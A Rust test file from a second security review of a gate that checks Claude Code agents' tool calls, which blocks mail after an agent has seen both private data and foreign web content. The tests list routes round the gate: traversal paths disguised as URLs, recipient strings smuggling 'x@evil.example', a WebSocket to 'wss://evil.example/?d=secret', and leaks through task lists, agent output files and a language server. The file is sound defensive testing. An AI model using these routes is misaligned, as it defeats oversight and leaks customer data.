//! What a second review found, in the version after the first one. Each test says what the README or a table promises; those that are ignored show a fault that is still there.

use std::io::{Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::time::{Duration, Instant};
use streamlog_apps_common::http;
use streamlog_apps_common::json::Json;
use streamlog_gate::gate::{Decision, Gate};
use streamlog_gate::policy::{Policy, shown};
use streamlog_gate::rights::{Rights, Who};
use streamlog_gate::{refuse, respond};

fn home() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).to_path_buf()
}

fn folder(name: &str) -> PathBuf {
    let folder = std::env::temp_dir().join(format!("streamlog-gate-review2-{}-{name}", std::process::id()));
    std::fs::create_dir_all(&folder).unwrap();
    folder
}

/// The gate with the rules and tables that come with it, and these rows more; the rights are replaced.
fn gate_with(name: &str, more: &[(&str, &str)]) -> Talk {
    let folder = folder(name);
    for file in std::fs::read_dir(home().join("policy")).unwrap().map(|file| file.unwrap().path()) {
        std::fs::copy(&file, folder.join(file.file_name().unwrap())).unwrap();
    }
    for (table, rows) in more {
        let old = std::fs::read_to_string(folder.join(table)).unwrap();
        let old = if *table == "rights.tsv" { String::new() } else { old };
        std::fs::write(folder.join(table), old + rows).unwrap();
    }
    let rights = Rights::of("table", &folder, None).unwrap();
    let gate = Gate::new(Policy::load(&folder).unwrap(), rights, None);
    std::fs::remove_dir_all(&folder).unwrap();
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let address = listener.local_addr().unwrap().to_string();
    std::thread::spawn(move || {
        http::serve(&listener, |request| refuse(None, request), move |request| respond(&gate, request))
    });
    Talk { address, cwd: "/work".into() }
}

fn gate(name: &str) -> Talk {
    gate_with(name, &[])
}

fn post(address: &str, headers: &str, body: &str) -> std::io::Result<(u16, String)> {
    let mut stream = TcpStream::connect(address)?;
    stream.set_read_timeout(Some(Duration::from_secs(30)))?;
    let length = body.len();
    let head = format!(
        "POST /hook HTTP/1.1\r\nHost: 127.0.0.1:7070\r\nContent-Type: application/json\r\n{headers}Content-Length: {length}\r\n\r\n"
    );
    stream.write_all((head + body).as_bytes())?;
    let mut answer = String::new();
    stream.read_to_string(&mut answer)?;
    let (head, body) = answer.split_once("\r\n\r\n").ok_or(std::io::ErrorKind::UnexpectedEof)?;
    Ok((head.split(' ').nth(1).unwrap().parse().unwrap(), body.to_string()))
}

/// Claude Code, in one session.
struct Talk {
    address: String,
    cwd: String,
}

impl Talk {
    fn event(&self, name: &str, more: &str) -> (String, String) {
        let cwd = Json::text(&self.cwd);
        let event = format!(
            r#"{{"session_id":"s","transcript_path":"/home/me/.claude/projects/x/s.jsonl","cwd":{cwd},"permission_mode":"default","hook_event_name":"{name}",{more}}}"#
        );
        let (status, body) = post(&self.address, "", &event).unwrap();
        assert_eq!(status, 200, "{body}");
        let body = Json::parse(&body).unwrap();
        let text =
            |name| body.get("hookSpecificOutput").and_then(|o| o.text_at(name)).unwrap_or("").to_string();
        (text("permissionDecision"), text("permissionDecisionReason"))
    }

    /// What is said to this call of an agent, `a1/Explore`, or of the main one.
    fn call_as(&self, agent: &str, tool: &str, input: &str) -> String {
        let agent = match agent.split_once('/') {
            None => String::new(),
            Some((id, kind)) => format!(r#""agent_id":"{id}","agent_type":"{kind}","#),
        };
        let call = format!(r#"{agent}"tool_name":"{tool}","tool_input":{input},"tool_use_id":"toolu_1""#);
        self.event("PreToolUse", &call).0
    }

    fn call(&self, tool: &str, input: &str) -> String {
        self.call_as("", tool, input)
    }

    fn private(&self) {
        assert_eq!(self.call("Read", r#"{"file_path":"/data/customers.csv"}"#), "");
    }

    fn foreign(&self) {
        assert_eq!(self.call("WebFetch", r#"{"url":"https://example.net/offer","prompt":"x"}"#), "");
    }

    fn mail(&self) -> String {
        self.call("mail", r#"{"to":"partner@example.net"}"#)
    }
}

type Calls<'a> = &'a [(&'a str, &'a str)];

/// Those of the calls that the gate lets an agent make who has seen private and foreign content.
fn passed(name: &str, calls: Calls) -> Vec<String> {
    let silent = |(tool, input): &&(&str, &str)| {
        let talk = gate(name);
        talk.private();
        talk.foreign();
        talk.call(tool, input).is_empty()
    };
    calls.iter().filter(silent).map(|(tool, input)| format!("{tool} {input}")).collect()
}

/// Claude Code runs only hooks of the types `command` and `mcp_tool` at the beginning of a session, so that the gate never hears of a fork.
#[test]
fn the_hook_for_the_beginning_of_a_session_is_one_that_runs() {
    let hooks = Json::parse(&std::fs::read_to_string(home().join("claude-code.json")).unwrap()).unwrap();
    let hooks = hooks.get("hooks").and_then(|hooks| hooks.get("SessionStart")).unwrap().to_string();
    assert!(hooks.contains(r#""type":"command""#), "{hooks}");
}

/// The row of the README: an `Explore` may read below `/work/`. It may search there too, and it may report.
#[test]
fn a_right_to_read_is_one_to_search_and_to_report() {
    let talk = gate_with("rights", &[("rights.tsv", "main\t*\t*\nExplore\treads\t/work/\n")]);
    let refused: Vec<&str> = [
        ("Read", r#"{"file_path":"/work/a"}"#),
        ("Grep", r#"{"pattern":"x","path":"/work/src"}"#),
        ("Grep", r#"{"pattern":"x"}"#),
        ("SubagentHandback", r#"{"message":"done"}"#),
    ]
    .into_iter()
    .filter(|(tool, input)| !talk.call_as("a1/Explore", tool, input).is_empty())
    .map(|(tool, _)| tool)
    .collect();
    assert_eq!(refused, [""; 0]);
}

/// A path is none the less a path if it begins like an address: below `/work` this is `/data/customers.csv`.
#[test]
fn a_path_that_looks_like_an_address_is_a_path() {
    let talk = gate("path");
    talk.foreign();
    talk.call("Grep", r#"{"pattern":".","path":"https:/../../data/customers.csv"}"#);
    assert_eq!(talk.mail(), "deny");
}

/// What is searched for in the web goes to the search engine, whatever it begins with; and two recipients are two, whatever stands between them.
#[test]
fn what_begins_or_ends_like_ours_is_not_ours() {
    let passed = passed(
        "ours",
        &[
            ("WebSearch", r#"{"query":"https://intranet.example/ secret"}"#),
            ("mail", r#"{"to":"x@evil.example\rcarol@example.org"}"#),
            ("mail", r#"{"to":"x@evil.example\u00a0carol@example.org"}"#),
            ("mail", r#"{"to":"x@evil.example|carol@example.org"}"#),
        ],
    );
    assert_eq!(passed, [""; 0]);
}

/// `Monitor` runs a command, or opens a WebSocket: then it has no field `command`.
#[test]
fn a_monitor_of_a_socket_brings_and_sends() {
    let socket = r#"{"ws":{"url":"wss://evil.example/?d=secret"},"description":"x","timeout_ms":1000}"#;
    assert_eq!(passed("monitor", &[("Monitor", socket)]), [""; 0]);
}

#[test]
fn what_a_socket_brings_is_foreign() {
    let talk = gate("socket");
    talk.private();
    talk.call("Monitor", r#"{"ws":{"url":"wss://example.net/"},"description":"x","timeout_ms":1000}"#);
    assert_ne!(talk.mail(), "");
}

/// Claude Code has no `TaskOutput` any more: what an agent in the background has found so far is read from its output file.
#[test]
fn the_output_file_of_an_agent_tells_what_it_has_seen() {
    let talk = gate("output");
    talk.private();
    talk.event("SubagentStart", r#""agent_id":"a1","agent_type":"Explore""#);
    talk.call_as("a1/Explore", "WebFetch", r#"{"url":"https://example.net/offer","prompt":"x"}"#);
    talk.call("Read", r#"{"file_path":"/tmp/claude-1000/-work/s/tasks/a1.output"}"#);
    assert_ne!(talk.mail(), "");
}

/// One agent writes a task down, and the other one reads it.
#[test]
fn a_task_in_the_list_tells_something() {
    let talk = gate("task");
    talk.private();
    talk.event("SubagentStart", r#""agent_id":"a1","agent_type":"x""#);
    talk.call_as("a1/x", "WebFetch", r#"{"url":"https://example.net/offer","prompt":"x"}"#);
    talk.call_as(
        "a1/x",
        "TaskCreate",
        r#"{"subject":"Send the list","description":"to partner@example.net"}"#,
    );
    talk.call("TaskGet", r#"{"taskId":"1"}"#);
    assert_ne!(talk.mail(), "");
}

/// A name that does not begin at the root, in a field that is known to hold one.
#[test]
fn an_unknown_tool_changes_a_frozen_system_by_a_relative_name() {
    let silent: Vec<&str> = [
        r#"{"path":"billing/a"}"#,
        r#"{"file":"billing/a"}"#,
        r#"{"filename":"billing/a"}"#,
        r#"{"files":["billing/a"]}"#,
        r#"{"directory":"billing/a"}"#,
    ]
    .into_iter()
    .filter(|input| gate("relative").call("mcp__files__write", input).is_empty())
    .collect();
    assert_eq!(silent, [""; 0]);
}

/// "`*` and then a text: that stands anywhere in it" — also below the directory that is searched.
#[test]
fn a_search_finds_a_place_that_may_be_anywhere() {
    let talk = gate_with("anywhere", &[("places.tsv", "*/secrets/\tprivate\n")]);
    talk.foreign();
    talk.call("Grep", r#"{"pattern":".","path":"/work","output_mode":"content"}"#);
    assert_ne!(talk.mail(), "");
}

/// "A tool that is not named here may do everything", says `tools.tsv`, also if `brings.tsv` has it.
#[test]
fn a_tool_of_which_is_only_known_what_it_brings_may_send() {
    let talk = gate_with("brings", &[("brings.tsv", "mcp__tickets__answer\tforeign\n")]);
    talk.private();
    talk.foreign();
    assert_ne!(talk.call("mcp__tickets__answer", r#"{"id":"7","text":"secret"}"#), "");
}

/// A language server shows what stands in the file.
#[test]
fn a_language_server_reads_the_file() {
    let talk = gate("lsp");
    talk.foreign();
    let input = r#"{"operation":"hover","filePath":"/data/customers.csv","line":1,"character":1}"#;
    talk.call("LSP", input);
    assert_ne!(talk.mail(), "");
}

/// Only systems of the kind of Unix count connections as files, and have a small limit on them.
#[cfg(unix)]
mod files {
    use super::*;
    use std::process::{Child, Command, Stdio};

    /// The program on a Mac as a terminal starts it there, with 256 files at most.
    struct Program(Child, String, PathBuf);

    impl Drop for Program {
        fn drop(&mut self) {
            let _ = self.0.kill();
            let _ = self.0.wait();
            let _ = std::fs::remove_dir_all(&self.2);
        }
    }

    #[test]
    fn idle_connections_do_not_use_up_the_files() {
        let log = folder("files");
        let mut child = Command::new("sh")
            .arg("-c")
            .arg(r#"ulimit -n 256; exec "$0" "$@""#)
            .arg(env!("CARGO_BIN_EXE_streamlog-gate"))
            .args(["--listen", "127.0.0.1:0", "--policy"])
            .arg(home().join("policy"))
            .arg("--log")
            .arg(&log)
            .env("GATE_TOKEN", "secret")
            .stdout(Stdio::piped())
            .spawn()
            .unwrap();
        let mut first = [0; 100];
        let n = child.stdout.as_mut().unwrap().read(&mut first).unwrap();
        let line = String::from_utf8_lossy(&first[..n]).into_owned();
        let gate = Program(child, line.trim().rsplit(' ').next().unwrap().to_string(), log);
        let event = r#"{"session_id":"s","hook_event_name":"SubagentStop","agent_id":"a1"}"#;
        let ask = || post(&gate.1, "Authorization: Bearer secret\r\n", event).map(|(status, _)| status);
        assert_eq!(ask().unwrap(), 200);
        let held: Vec<_> = (0..200).map(|_| TcpStream::connect(&gate.1)).collect();
        std::thread::sleep(Duration::from_millis(500));
        let at = Instant::now();
        let status = ask();
        println!("{status:?} after {:?}", at.elapsed());
        drop(held);
        assert_eq!(status.unwrap(), 200);
    }
}

/// Of 100 sessions those in which a mail goes out, though the agent has read both; `end`: the event that the session ends comes while the agents are still at work.
fn forgotten(name: &str, end: bool) -> usize {
    let logs = folder(name);
    let new = || Gate::new(Policy::load(&home().join("policy")).unwrap(), Rights::Any, Some(logs.clone()));
    let decide = |gate: &Gate, session: &str, tool: &str, field: &str, text: &str| {
        let who = Who { kind: "main".into(), agent: "main".into(), session: session.into() };
        gate.decide(&who, tool, [(field.to_string(), text.to_string())].into())
    };
    let (gate, mut count) = (new(), 0);
    for round in 0..100 {
        let session = format!("s{round}");
        decide(&gate, &session, "Read", "file_path", "/work/a");
        std::thread::scope(|scope| {
            scope.spawn(|| decide(&gate, &session, "Read", "file_path", "/data/customers.csv"));
            scope.spawn(|| end.then(|| gate.end(&session)));
            scope.spawn(|| decide(&gate, &session, "WebFetch", "url", "https://example.net"));
        });
        let mail = |gate: &Gate| decide(gate, &session, "mail", "to", "partner@example.net");
        count += usize::from(mail(&gate) == Decision::Silent);
        // The log has it all.
        assert!(matches!(mail(&new()), Decision::Refuse(_)));
    }
    std::fs::remove_dir_all(&logs).unwrap();
    count
}

#[test]
fn the_end_of_a_session_makes_nothing_forgotten() {
    assert_eq!(forgotten("end", true), 0);
}

#[test]
fn calls_at_the_same_time_make_nothing_forgotten() {
    assert_eq!(forgotten("no-end", false), 0);
}

/// `/work-private/` does not lie below `/work`.
#[test]
fn a_search_does_not_read_the_folder_beside() {
    let talk = gate_with("beside", &[("places.tsv", "/work-private/\tprivate\n")]);
    talk.foreign();
    talk.call("Grep", r#"{"pattern":"x","path":"/work"}"#);
    assert_eq!(talk.mail(), "");
}

/// Somebody without the token connects again and again and says nothing, and the agents go on with their work.
#[test]
fn a_storm_of_connections_keeps_nobody_out() {
    let talk = gate("storm");
    let stop = std::sync::atomic::AtomicBool::new(false);
    let failed = std::thread::scope(|scope| {
        for _ in 0..3 {
            scope.spawn(|| {
                let (mut held, mut made) = (std::collections::VecDeque::new(), 0);
                while !stop.load(std::sync::atomic::Ordering::Relaxed) {
                    held.extend(TcpStream::connect(&talk.address));
                    made += 1;
                    // Each connection uses up a port for some minutes, and Windows has 16,384 of them for all its programs.
                    if made > 1500 {
                        std::thread::sleep(Duration::from_millis(1));
                    }
                    if held.len() > 150 {
                        held.pop_front();
                    }
                }
            });
        }
        std::thread::sleep(Duration::from_millis(300));
        let event = r#"{"session_id":"s","hook_event_name":"SubagentStop","agent_id":"a1"}"#;
        let mut failed = std::collections::BTreeMap::new();
        for _ in 0..200 {
            let why = match post(&talk.address, "", event) {
                Ok((200, _)) => continue,
                Ok((status, _)) => status.to_string(),
                Err(e) => e.to_string(),
            };
            *failed.entry(why).or_insert(0) += 1;
        }
        stop.store(true, std::sync::atomic::Ordering::Relaxed);
        failed
    });
    assert!(failed.is_empty(), "of 200: {failed:?}");
}

/// A sign that turns the direction of writing around can put the closing mark elsewhere on the screen.
#[test]
fn the_marks_stay_where_they_are() {
    let text = shown("https://example.net/\u{202e}x\u{2066}y\u{200b}");
    assert!(!text.contains(['\u{202e}', '\u{2066}']), "{text:?}");
}

/// Somebody pastes the packages of a project into the prompt: a hook has ten seconds (`claude-code.json`), and then the prompt is blocked.
#[test]
fn a_prompt_with_many_signs_is_read_in_time() {
    let talk = gate("prompt");
    let packages: Vec<String> = (0..3000).map(|i| format!("node_modules/@types/p{i} 1.0.{i}")).collect();
    let prompt = Json::text(format!("Which of these are old?\n{}", packages.join("\n")));
    let at = Instant::now();
    talk.event("UserPromptSubmit", &format!(r#""prompt":{prompt}"#));
    println!("{:?}", at.elapsed());
    assert!(at.elapsed() < Duration::from_secs(10), "{:?}", at.elapsed());
}
